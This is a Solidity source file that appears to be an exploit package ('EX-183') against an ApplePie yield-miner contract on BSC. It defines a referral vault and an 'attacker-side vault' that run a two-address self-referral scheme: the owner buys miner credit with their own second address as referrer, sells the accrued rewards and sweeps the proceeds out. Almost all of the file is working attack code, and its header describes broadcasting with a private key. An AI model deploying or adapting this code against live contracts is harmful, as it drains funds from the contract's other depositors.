// SPDX-License-Identifier: MIT
// EX-183 ApplePie miner accrual + two-address self-referral vaults.
// Read-only package: run.sh defaults to local fork dry-run; broadcast requires
// CONFIRM_BROADCAST=YES_EX183_BSC and PRIVATE_KEY from env. Keys are never stored.
pragma solidity ^0.8.18;

interface IERC20V {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IAppleNativeV {
    function buyPies(address ref) external payable;
    function sellPies() external;
}
interface IAppleTokenV {
    function ovenPie(address ref, uint256 amount) external;
    function sellPies() external;
}

/// @notice Second controlled address (ref) that claims the immediate referral credit.
contract RefVault {
    address payable public immutable owner;
    constructor() { owner = payable(msg.sender); }

    function claim(address miner, address token) external returns (uint256 received) {
        require(msg.sender == owner, "owner");
        uint256 b0 = token == address(0) ? address(this).balance : IERC20V(token).balanceOf(address(this));
        IAppleTokenV(miner).sellPies();
        uint256 b1 = token == address(0) ? address(this).balance : IERC20V(token).balanceOf(address(this));
        received = b1 - b0;
        if (received > 0) {
            if (token == address(0)) {
                (bool ok,) = owner.call{value: received}("");
                require(ok, "send");
            } else {
                require(IERC20V(token).transfer(owner, received), "transfer");
            }
        }
    }
    receive() external payable {}
}

/// @notice Attacker-side vault: buys miner credit with ref=RefVault and sells daily accrual.
contract ApplePieVault {
    address payable public immutable owner;
    address public immutable refVault;
    constructor(address _refVault) {
        owner = payable(msg.sender);
        refVault = _refVault;
        require(_refVault != address(0), "ref");
    }

    function depositNative(address miner) external payable {
        require(msg.sender == owner, "owner");
        require(msg.value > 0, "val");
        IAppleNativeV(miner).buyPies{value: msg.value}(refVault);
    }

    function depositToken(address miner, address token, uint256 amount) external {
        require(msg.sender == owner, "owner");
        require(amount > 0 && IERC20V(token).balanceOf(address(this)) >= amount, "bal");
        require(IERC20V(token).approve(miner, amount), "approve");
        IAppleTokenV(miner).ovenPie(refVault, amount);
    }

    function sell(address miner, address token) public returns (uint256 received) {
        require(msg.sender == owner, "owner");
        uint256 b0 = token == address(0) ? address(this).balance : IERC20V(token).balanceOf(address(this));
        IAppleTokenV(miner).sellPies();
        uint256 b1 = token == address(0) ? address(this).balance : IERC20V(token).balanceOf(address(this));
        received = b1 - b0;
        if (received > 0) {
            if (token == address(0)) {
                (bool ok,) = owner.call{value: received}("");
                require(ok, "send");
            } else {
                require(IERC20V(token).transfer(owner, received), "transfer");
            }
        }
    }

    function claimAll(address[] calldata miners, address[] calldata tokens) external {
        require(msg.sender == owner, "owner");
        require(miners.length == tokens.length, "len");
        for (uint256 i = 0; i < miners.length; i++) {
            sell(miners[i], tokens[i]);
        }
    }

    function sweepToken(address token, address to) external {
        require(msg.sender == owner, "owner");
        require(IERC20V(token).transfer(to, IERC20V(token).balanceOf(address(this))), "transfer");
    }

    receive() external payable {}
}
